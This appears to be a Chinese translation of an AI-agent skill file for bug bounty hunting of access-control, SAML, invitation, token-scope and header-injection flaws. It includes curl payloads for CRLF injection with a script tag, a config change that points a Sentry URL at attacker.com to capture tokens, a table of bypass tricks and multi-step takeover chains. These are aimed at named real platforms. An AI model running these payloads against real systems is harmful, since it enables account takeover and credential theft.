---
name: hunt-misc
description: Hunting skill for misc vulnerabilities. Built from public bug bounty reports. Use when hunting misc on any target.
sources: github, hackerone_public
curation: uncited
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-misc/SKILL.md](../../../../skills/hunt-misc/SKILL.md)

## 皇冠明珠目标

**为什么这类漏洞能拿钱：**
MISC 漏洞涵盖访问控制失效、信息泄露、会话/认证逻辑缺陷以及错误配置——这些类别始终产生最高赏金，因为它们直接映射到业务影响：数据暴露、账户接管、权限提升和基础设施失陷。

**最高价值目标：**

- **带角色层级的 SaaS 平台**（Shopify、GitHub、GitLab）：owner/admin/staff/guest 之间的任何边界都是权限提升面
- **身份/认证流程**：邀请链接、密码重置、SAML SSO、OAuth token scopes
- **多租户系统**：一个租户触及另一个租户的数据
- **内部 API**：LFS 端点、pre-receive 钩子、假定调用者可信的内部 GraphQL/REST
- **域/DNS 管理功能**：转移控制、子域委托
- **令牌/凭据管理**：PAT 作用域、部署密钥、存储在配置字段中的 API 令牌

**回报最高的资产类型：**

- 核心产品 API（不是营销子域）
- 企业版/自托管版本（GitHub Enterprise、GitLab EE）
- 合作伙伴/协作者邀请系统
- OAuth 应用集成和 webhook 端点

---

## 攻击面信号

**需要关注的 URL 模式：**

```
/admin/*/transfer
/invitations/*
/partners/*/accept
/api/v*/repos/*/lfs/*
/-/settings/integrations/sentry
/api/v*/user/installations
/hooks/pre-receive/*
/reset-password?token=
/auth/saml/callback
/api/v*/packages/pypi/*
```

**响应头信号：**

```
X-Request-Id (pitchfork/Rack — check for header injection)
X-Shopify-Shop-Api-Call-Limit
X-GitLab-*
```

**暴露内部面的 JS 模式：**

```javascript
// Look for hardcoded internal API paths
fetch('/internal/api/
graphql { installations(
"scope": [], // empty scopes on tokens
"permissions": {"contents": "read"} // minimal scope PATs
```

**技术栈信号：**

- Ruby/Rack 中间件（`pitchfork` 中的 CRLF 注入风险）
- 企业实例上启用的 SAML SSO
- PyPI 代理/镜像配置（依赖混淆）
- Sentry 错误跟踪集成字段（SSRF/令牌泄露向量）
- 多角色邀请系统（合作伙伴、员工、协作者）

---

## 逐步漏洞挖掘方法论

1. **梳理所有角色/权限边界**——枚举每个角色层级（owner → admin → staff → guest → removed），并记录每个角色*应该*看到什么

   **标记规范（Marker Discipline）：** 在通过向各角色测试数据注入唯一令牌/标识符来探测角色边界时，标记必须是唯一的随机字母数字字符串（8+ 字符，不含英文单词，不含协议关键字）。坏标记：`test`、`marker`、`attacker`、`evil`、`admin`、`AAAA`。好标记：`cpmark987abc`、`x4hd2k9pq`。在声称任何反射之前，先在基线（无标记）响应中搜索该标记——如果它自然出现，就更换你的标记。

   **响应体差异规则（Body-Diff Rule）：** 权限绕过声明需要响应 BODY 差异，而不仅是状态码。与基线逐字节相同的 200 OK 不是绕过。在声称绕过之前，始终并排 diff 响应体。仅凭状态码的声明是漏洞赏金平台上最常见的被判 N/A 的类别。

2. **端到端测试邀请流程**——在未完成验证步骤的情况下接受邀请；修改邀请令牌；测试以不同用户身份接受邀请是否授予访问权

3. **测试移除后的访问**——将用户添加到资源，再将其移除，然后测试其会话/令牌是否仍授予访问权（特别是在公司/组织移除之后）

4. **Fuzz 令牌作用域强制**——创建具有最小作用域或无作用域的 PAT/令牌，然后调用*应该*需要更高作用域的 API 端点

5. **测试跨租户资源访问**——作为租户 A，尝试通过操纵 ID、路径或请求头来读写租户 B 的资源

6. **探测内部/未文档化的 API 端点**——寻找 LFS 端点、内部 GraphQL 操作、pre-receive 钩子环境、webhook 投递日志

7. **检查 SAML/SSO 逻辑**——通过剥离签名、修改 NameID、重放断言或操纵 XML 命名空间来测试签名校验绕过

8. **审计配置字段是否存在 SSRF/令牌渗出**——管理设置中的任何 URL 字段（Sentry DSN、webhook URL、代理 URL）都是潜在的 SSRF 或凭据泄露

9. **测试密码重置和邮箱验证流程**——跳过邮箱验证步骤；测试重置令牌是否限定于单个用户；测试令牌复用

10. **检查 HTTP 请求头注入点**——任何通过 Ruby/Rack 中间件传入响应头的用户可控输入；测试 CRLF 序列

11. **验证 DNS/子域卫生**——枚举子域，检查悬空 CNAME 记录，验证 SPF/DMARC/DKIM 记录

12. **测试包注册表代理配置**——寻找通过转发请求到公共注册表（PyPI、npm、RubyGems）实现的依赖混淆

---

## Payload 与检测模式

**CRLF/请求头注入（Ruby Net::HTTP、Rack/pitchfork）：**

```bash
# Test CRLF in header values
curl -v "https://target.com/path" \
  -H $'X-Custom: value\r\nInjected-Header: evil'

# URL-encoded variant
curl -v "https://target.com/redirect?url=https://evil.com%0d%0aSet-Cookie:%20session=attacker"

# Test in pitchfork/Rack apps — inject via query param reflected in Location header
curl -v "https://shop.myshopify.com/login?return_to=%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"
```

**通过邀请绕过实现权限提升：**

```bash
# Accept invitation without email verification
curl -X POST "https://target.com/invitations/INVITE_TOKEN/accept" \
  -H "Cookie: session=UNVERIFIED_SESSION" \
  -d '{"role":"admin"}'

# Test invitation token for another user
curl -X GET "https://target.com/partners/PARTNER_ID/invitation/accept?token=LEAKED_TOKEN" \
  -H "Cookie: session=VICTIM_SESSION"
```

**令牌作用域绕过（GitHub/GitLab PAT）：**

```bash
# Call privileged endpoint with minimal-scope token
curl -H "Authorization: token ghp_MINIMAL_SCOPE_TOKEN" \
  "https://api.github.com/repos/org/private-repo/issues"

# Test suspended installation access
curl -H "Authorization: Bearer USER_TO_SERVER_TOKEN" \
  "https://api.github.com/app/installations/SUSPENDED_INSTALL_ID"
```

**通过配置 URL 字段实现 SSRF（Sentry 集成）：**

```bash
# Change Sentry URL to internal listener
curl -X PUT "https://gitlab.com/api/v4/projects/PROJECT_ID/services/sentry" \
  -H "PRIVATE-TOKEN: MAINTAINER_TOKEN" \
  -d '{"api_url": "https://attacker.com/capture", "auth_token": "sentry_token"}'
```

**ReDoS 检测：**

```bash
# Test Ruby URI parser
ruby -e 'require "uri"; URI.parse("http://a.com?" + "a"*5000 + "##")'

# Test IPAddr
ruby -e 'require "ipaddr"; IPAddr.new("0." * 1000 + "0")'

# Timing-based detection
time curl "https://target.com/search?q=aaaa" # baseline
time curl "https://target.com/search?q=$(python3 -c 'print("a"*5000 + "##")')"
```

**用于源码侦察的 Grep 模式：**

```bash
# Find SAML signature verification
grep -r "validate_signature\|verify_signature\|skip.*signature" --include="*.rb"

# Find hardcoded or weak scope checks
grep -r "without_scope\|any_scope\|scope.*bypass" --include="*.rb"

# Find invitation acceptance without verification
grep -r "accept.*invitation\|invitation.*accept" --include="*.rb" | grep -v "verified\|confirmed"

# Find internal API routes
grep -r "internal_api\|/_internal/\|/internal/" --include="*.rb" --include="*.js"
```

**悬空子域 / DNS 检查：**

```bash
# Check for obsolete DNS records
dig CNAME handbook.gitlab.com
curl -sI https://handbook.gitlab.com | head -5
# Look for NXDOMAIN or 404 on hosting provider = takeover candidate

# SPF check
dig TXT rubylang.org | grep spf
# Missing or ~all = email spoofing risk
```

---

## 常见根因

1. **软删除而不使权限失效**——将用户从组织移除会将其标记为已移除，但不会撤销活跃会话或缓存的权限检查；后续 API 调用仍使用旧的认证上下文

2. **接受邀请没有验证闸门**——开发者乐观地实现邀请流程（假定收到邮件的用户是合法的），并在令牌被不同会话消费时跳过重新验证

3. **令牌作用域只在签发时检查，而非使用时**——PAT/OAuth 作用域在创建令牌时验证，但各个 API 端点处理器不会重新检查作用域，而是信任可能存在缺口的中间件

4. **基于角色的访问控制只在 UI 层检查**——前端对受限角色隐藏按钮，但后端 API 端点不强制执行同样的限制；直接 API 调用绕过 UI 闸控

5. **SAML XML 解析怪癖**——签名只覆盖文档的一部分；XML 规范化差异允许未签名内容通过验证；命名空间前缀攻击

6. **配置/URL 字段被信任为内部**——集成 URL 字段（Sentry、webhook）被假定只能由受信任管理员设置；维护者级别角色可以修改它们来渗出令牌

7. **Ruby 通过字符串插值实现请求头注入**——开发者通过字符串拼接构造 HTTP 响应头而不清洗换行符；Rack 3 的行为变化暴露了先前隐藏的缺陷

8. **代理/镜像配置把所有请求转发到上游**——包注册表被配置为回退到公共注册表，而不限制哪些包仅限内部使用，从而启用依赖混淆

9. **pre-receive 钩子环境暴露特权上下文**——钩子脚本运行时可以访问不应为用户可读的内部环境变量、git 内部数据或 SSH 密钥

10. **多设备会话设计与会话固定混为一谈**——工程师通过签发永不过期的令牌来实现“跨设备记住我”，把它当作功能，却制造了持久访问风险

11. **服务器策略响应被误认为基于状态的存在性预言机**——当多种不同路径类型都返回相同的响应形态时，应怀疑是服务器端黑名单/策略过滤器，而不是真正的文件存在 / 用户存在 / 资源存在预言机。工程师添加一刀切过滤器（例如“阻止任何以 `.config`/`.ashx`/`.asmx`/`.svc` 结尾的路径”），无论底层文件是否存在都返回同样的错误。不要从“被阻止”推断“文件存在”；用独立信号验证（Collaborator 回调、大规模响应时间差异，或带外确认）。教训：SharePoint 的 `download.aspx?SourceUrl=` 对 `.ashx`/`.asmx`/`.svc`/`.config` 扩展名都返回 `"blocked from this Web site by the server administrators"`，无论底层文件是否存在——看起来像文件存在预言机，实际上是扩展名黑名单。把它当作前者产生了一份“发现的客户自定义品牌端点”列表，而这些端点实际并不存在。

---

## 绕过技术

**防御者缓解措施及如何绕过：**

| 防护                        | 绕过                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------ |
| 邀请上的邮箱验证            | 在验证步骤完成前用不同会话接受令牌；测试令牌是单次使用还是多次使用                   |
| API 端点上的角色检查        | 寻找跳过中间件的替代 API 版本（`/v3/` vs `/v4/`）、GraphQL 别名或内部端点            |
| SAML 签名校验               | 完全剥离签名元素；使用 XML 命名空间混淆；注入额外的未签名 `Assertion` 元素           |
| PAT 作用域强制              | 寻找在集合级别检查作用域但不检查单个子资源的端点；测试遗留 API 版本                  |
| 移除用户时的令牌撤销        | 在组织级撤销但不在应用/安装级撤销；测试跨安装令牌复用                                |
| 请求头值上的输入清洗        | 尝试 `%0d%0a`、`\r\n`、`\u000d\u000a`、空字节后跟 CRLF；测试中间件版本特定的解析差异 |
| 将内部 API 限制为 localhost | 寻找 SSRF 向量（Sentry URL、webhook URL）让服务器替你调用内部端点                    |
| ReDoS 正则加固              | 尝试不同锚点——如果 `#` 已修补，尝试 `?`、`%` 或其他触发回溯的 RFC 特殊字符           |
| 依赖固定                    | 略微修改包名（typosquatting）或针对未发布到公共注册表的内部包名                      |
| 子域认领校验                | 监控托管服务商账户删除；使用证书透明度日志找出未认领的子域                           |

---

## Gate 0 验证

在编写报告之前，先回答这三个问题：

1. **攻击者现在能做什么？**
   必须是具体行动：读取客户 PII、提升为管理员角色、接管账户、转移域资产、渗出 API 令牌、注入响应头。“可能潜在……”并不充分。

2. **受害者会失去什么？**
   必须映射到真实资产：客户数据、账户控制权、金融资产（域名）、凭据、代码仓库内容或平台信任。“未遵循安全最佳实践”不是有效答案。

3. **能否从零开始 10 分钟内复现？**
   写出精确步骤（无需特殊工具，无需依赖运气的竞态条件）。如果你需要预先存在的条件（例如必须已经是维护者），请明确说明并验证这些条件对攻击者而言是可实际达成的。

---

## 真实影响示例

**场景 A —— 通过未验证的合作伙伴邀请实现权限提升（Shopify 级）**
攻击者收到一个低权限角色的合作伙伴邀请链接。在完成邮箱验证之前，他在以不同账户（或无账户）认证的会话中使用该邀请令牌。平台在未确认身份的情况下授予了更高的合作伙伴角色，使攻击者能够访问商家数据、安装应用，或修改合作伙伴账户中所有店铺的配置。业务影响：在未建立合法关系的情况下，获得对数百个商家店铺的完整合作伙伴级访问权。

**场景 B —— 移除后跨租户数据持久化（Shopify/GitLab 级）**
一名权限受限的员工在争议后被从公司账户移除。其会话令牌仍然有效，因为撤销操作只更新成员表，而不更新会话存储。前员工在离职后数天或数周内继续通过直接 API 调用访问客户 PII、订单数据和财务报表。业务影响：GDPR/CCPA 泄露暴露、潜在的勒索筹码、竞争情报窃取。

**场景 C —— SAML 签名绕过导致账户接管（GitHub Enterprise 级）**
攻击者以启用了 SAML SSO 的 GitHub Enterprise 实例为目标，构造一个 SAML 响应，其中 `Signature` 元素被剥离或移动为只覆盖非关键断言属性。XML 解析器接受该文档为有效；签名验证器通过，因为被签名的子元素校验正确；未签名部分中的 NameID（用户名/邮箱）被设为受害管理员账户。攻击者在对受害者密码或 MFA 一无所知的情况下以受害者身份通过认证。业务影响：对企业中所有私有仓库、CI/CD 密钥和 GitHub Actions 工作流的完整管理员访问。

---

## 利用链与组合（高级漏洞挖掘）

检查清单告诉你一次该找什么漏洞。高级工作将原语组合成多步评估以达成影响。下面每条利用链都由本技能方法论和根因中的现有原语构建——再配上相邻技能中的次级原语。它们共同的模式是：**次级原语才是产生影响的环节**。单独的软删除 IDOR 是 N/A；把它与不使会话失效的会话存储配对，就是 High。

### 利用链 1 —— 软删除 + 移除后会话持久化 → 跨租户 PII

- **A.** 找出一个“移除成员”端点，它翻转 `active=false` 标志或删除成员行，但不会使用户的会话失效，也不会撤销其已签发的令牌（根因 #1：软删除而不使权限失效）。
- **B.** 以即将被移除的员工身份登录；捕获会话 cookie / PAT。
- **C.** 让组织管理员通过正常流程移除该用户。等待。使用捕获的令牌重新发出相同的 API 调用（`GET /admin/orders`、`GET /admin/payouts`、`GET /admin/customers`）。
- **影响：** 移除后数天或数周内 API 调用持续成功——缓存的权限检查通过旧的认证上下文。GDPR/CCPA 泄露暴露；潜在勒索筹码；竞争情报窃取。
- **真实形态：** Shopify 已移除员工会话持久化类别（2022）；GitLab 移除后缓存权限类别。与 `hunt-ato` Path 5（会话固定）配对。

### 利用链 2 —— 邀请令牌复用 + 跳过验证 → 特权角色注入

- **A.** 在目标处收到一个低权限角色的邀请链接。
- **B.** 在完成邮箱验证之前，从不同会话（无痕浏览器 / 匿名请求）POST 该邀请令牌。
- **C.** 服务器授予被邀请的角色，而不重新验证消费令牌的会话是否匹配被邀请的邮箱——新身份继承了邀请的作用域。
- **影响：** 在不拥有被邀请邮箱地址的情况下获得提权的立足点。对于合作伙伴门户邀请（合作伙伴层角色管理数百个下游商家），这是 Shopify Partners 级的 Critical。
- **真实形态：** 2020-2022 年多个 H1 Shopify Partners 披露（根因 #2）。与 `hunt-auth-bypass` 步骤 7（邀请流程验证）配对。

### 利用链 3 —— Ruby 请求头中的 CRLF + 缓存投毒 → CDN 规模的批量存储型 XSS

- **A.** 找出 Ruby `Net::HTTP` / Rack 响应头中的 CRLF 注入——用户可控值流入 `Location:` 或自定义 `X-*` 头（根因 #7：Ruby 通过字符串插值实现请求头注入）。
- **B.** 注入 `%0d%0aSet-Cookie: session=attacker` 或重复的 `Cache-Control: public, max-age=3600`，污染跨 CDN 层的缓存键规范化。
- **C.** 缓存在整个 max-age 期间存储被投毒的响应。受影响地理区域内每个 CDN 边缘访客都会收到攻击者的 `Set-Cookie` 或攻击者控制的响应体。
- **影响：** 在完整 CDN 规模上的跨客户 XSS / 会话固定；持续到缓存 TTL 过期；影响访问该路径的每个访客。
- **真实形态：** GitLab CRLF + 缓存投毒链（H1 #1160407 / Iustin Ladunca，2021）；Rack 3 行为变化生态公告（2022-2023）。与 `hunt-cache-poison` 引用 #7 和 #10（Akamai 逐跳类别）配对。

### 利用链 4 —— SAML XSW + 解析器差异 → 管理员声明注入 → SSO ATO

- **A.** 通过合法认证流程捕获有效的 SAMLResponse（在 Burp 中过滤 `/saml/acs` 或 `/Shibboleth.sso` 上的 `SAMLResponse=` POST 请求体）。
- **B.** 注入一个同级 `<Assertion>` 元素，使签名检查 XML 解析器（REXML/Xerces）解析到与业务逻辑 XML 解析器（Nokogiri/JAXP）不同的节点。对良性外层断言签名；把 `<NameID>admin@victim</NameID>` 嵌入未签名的内层断言。
- **C.** SP 对外层元素校验签名；SP 业务逻辑读取内层元素；在无密码或 MFA 的情况下假定管理员角色。
- **影响：** 完全的企业 SSO 失陷。每个受 SAML 闸控的应用在会话生命周期内继承被伪造的管理员身份。
- **真实形态：** GitHub Enterprise CVE-2025-25291 / CVE-2025-25292（解析器差异，2025）；samlify CVE-2025-47949。交叉引用 `hunt-auth-bypass` 已公开披露报告引用 #5 和 #7，以及根因 #5（SAML XML 解析怪癖）。

### 利用链 5 —— 令牌作用域只在签发时检查而非使用时 → 通过低作用域 PAT 跨租户写入

- **A.** 创建一个只具有 `read:user` 作用域的个人访问令牌 / OAuth 令牌。通过 `GET /api/me/tokens` 确认。
- **B.** 调用一个本应需要 `write:*` 的写入端点（例如 `DELETE /repos/{org}/{repo}/issues/{n}`）。服务器通过中间件检查“是否已认证”，但单个处理器不会重新验证 PAT 的作用域子集。
- **C.** 尽管令牌是只读的，写入操作仍然成功。
- **影响：** PAT 作用域模型在功能上失效——每个只读令牌在受影响端点上等价于写令牌。任何拥有泄露 PAT 的人都能在用户群中大规模利用。
- **真实形态：** GitHub PAT 作用域在签发时而非使用时检查类别（根因 #3）。与步骤 4（PAT 作用域强制 fuzzing）及 `hunt-api-misconfig` JWT 作用域绕过配对。

### 利用链 6 —— OAuth `redirect_uri` 允许列表处的子域接管 → 认证码窃取 → ATO

- **A.** 通过 `/oauth/authorize` 流程枚举 OAuth `redirect_uri` 允许列表；注意静态列表中的任何通配符 `*.target.com` 或接管候选主机名。
- **B.** 找出一个可接管的子域（`legacy.target.com` 被 CNAME 到已删除的 Vercel 项目 / Heroku 应用 / S3 桶——`hunt-subdomain` 步骤 1）。
- **C.** 认领该子域。托管一个 OAuth 回调接收器。把受害者发送到 `/oauth/authorize?redirect_uri=https://legacy.target.com/cb&response_type=code&...`。认证码落到攻击者主机上。通过令牌端点兑换。ATO。
- **影响：** 针对受影响客户端每次运行 OAuth 流程时都能实现持久的 1-click ATO。
- **真实形态：** Microsoft Azure DevOps `cloudapp.azure.com` + 通配符 `*.visualstudio.com` reply_to 链（Binary Security，2022 年 11 月）。交叉引用 `hunt-subdomain` 已公开披露报告引用 #12。

### 操作者级模式

当你在 A 处确认了一个 misc 原语时，**立即**问：什么状态机、缓存层、兄弟端点或认证状态偏差能将其放大？第一个原语是入场券，利用链才是交付物。本技能包中每个 Workstream-A 技能引用都至少与上面一种利用链形态配对：

- `hunt-auth-bypass` —— 利用链 2、4、5
- `hunt-cache-poison` —— 利用链 3
- `hunt-saml` —— 利用链 4
- `hunt-subdomain` —— 利用链 6
- `hunt-ato` —— 利用链 1、2、5、6（所有终端影响路径）

---

## 相关技能与利用链

- **`hunt-saml`** —— SAML 签名包装（XSW1–XSW8）是典型的“misc 认证”Critical。利用链原语：SAML XSW + `hunt-saml` AttributeStatement 注入 → NameID 替换 → 通过 SSO 在无密码情况下接管受害者管理员。
- **`hunt-business-logic`** —— Misc 角色/权限不同步缺陷与业务逻辑状态机缺陷重叠。利用链原语：业务逻辑（验证前邀请）+ 无身份确认的角色分配 → 租户接管。
- **`hunt-auth-bypass`** —— 会话撤销缺口和过期令牌问题都是纯粹的认证绕过原语。利用链原语：被移除用户保留会话令牌 → `hunt-auth-bypass` → 离职后数据渗出和持久访问。
- **`hunt-ato`** —— 大多数 misc 认证缺陷最终都走向账户接管。利用链原语：签名剥离 / NameID 注入 + `hunt-ato` Path 6（JWT/SAML 操纵）→ 企业范围的管理员 ATO。
- **`security-arsenal`** —— 加载 SAML Raider payload 包、会话撤销探测检查清单，以及 Always-Rejected 列表（认证上的速率限制、理论性问题、无敏感 PII 的用户枚举）。
- **`triage-validation`** —— 应用 7-Question Gate 加响应体差异规则：misc 缺陷是 N/A 比例最高的类别——状态不同步声明需要具体的跨租户读取或管理操作 PoC，而不能只是“API 允许我调用它”。
